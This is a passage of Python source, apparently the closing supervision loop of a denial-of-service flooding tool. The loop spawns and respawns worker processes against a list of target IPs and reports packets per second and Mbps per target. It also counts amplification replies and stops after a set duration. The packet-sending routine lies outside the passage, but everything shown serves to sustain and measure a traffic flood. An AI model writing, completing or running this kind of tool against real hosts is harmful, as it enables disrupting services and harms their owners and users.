    if hasattr(signal, 'SIGTERM'):
        signal.signal(signal.SIGTERM, shutdown)

    use_tui = (HAS_CURSES and not cfg['json'] and not cfg['no_tui']
               and sys.stdout.isatty() and not cfg['log'])

    if use_tui:
        flag = [False]

        def ticker():
            while not flag[0]:
                time.sleep(STATS_INTERVAL)
                if stop.is_set():
                    flag[0] = True
                    return
                if paused[0]:
                    for p in procs:
                        if p is not None:
                            try:
                                p.terminate()
                            except Exception:
                                pass
                    for i in range(len(procs)):
                        if procs[i] is None or not procs[i].is_alive():
                            boot(i)
                for i in range(len(procs)):
                    p = procs[i]
                    if p is not None and not p.is_alive():
                        procs[i] = None
                if cfg['respawn'] and not paused[0]:
                    while live() < cfg['procs']:
                        for i in range(len(procs)):
                            if procs[i] is None:
                                boot(i); break
                        else:
                            break
                for ip, v in snap.per.items():
                    totals[ip] += int(v * STATS_INTERVAL)
                if cfg['duration'] and time.time() - start >= cfg['duration']:
                    flag[0] = True

        threading.Thread(target=ticker, daemon=True).start()
        try:
            curses.wrapper(tui, cfg, snap, flag, paused)
        except KeyboardInterrupt:
            pass
        if flag[0] and not stop.is_set():
            shutdown()
    else:
        while True:
            time.sleep(STATS_INTERVAL)
            now = time.time()
            dt = max(0.05, now - last)
            last = now
            for i in range(len(procs)):
                p = procs[i]
                if p is not None and not p.is_alive():
                    procs[i] = None
            if cfg['respawn']:
                while live() < cfg['procs']:
                    for i in range(len(procs)):
                        if procs[i] is None:
                            boot(i); break
                    else:
                        break
            grand = 0
            for ti, ip in enumerate(cfg['targets']):
                d = 0
                for pi in range(cfg['procs']):
                    off = pi * cfg['threads'] * len(cfg['targets'])
                    for k in range(ti * cfg['threads'],
                                   (ti + 1) * cfg['threads']):
                        d += pkts[off + k]
                if d:
                    grand += d
                    pps = d / dt
                    mbps = d * (cfg['size'] + 28) * 8 / (dt * 1e6)
                    totals[ip] += d
                    if cfg['json']:
                        print('{"t":%.0f,"target":"%s","pps":%.0f,"mbps":%.3f}'
                              % (now, ip, pps, mbps))
                    else:
                        print(style.GREEN + "[>>] " + style.RESET +
                              "%s | %.0f pps | %.2f Mbps | tx=%s"
                              % (ip, pps, mbps, human(totals[ip])))
                    if logf:
                        try:
                            logf.write("%.0f,%s,%.0f,%.3f\n" % (now, ip, pps, mbps))
                        except OSError:
                            pass
            if not cfg['json']:
                extra = ''
                if amp is not None:
                    extra = ' | replies=%.0f pps' % (amp[0] / dt)
                    amp[0] = 0
                print(style.BLUE + "[==]" + style.RESET +
                      " TOTAL %.2f Mbps | procs=%d/%d%s"
                      % (grand * (cfg['size'] + 28) * 8 / (dt * 1e6),
                         live(), cfg['procs'], extra))
            if cfg['duration'] and time.time() - start >= cfg['duration']:
                shutdown()


if __name__ == '__main__':
    main()
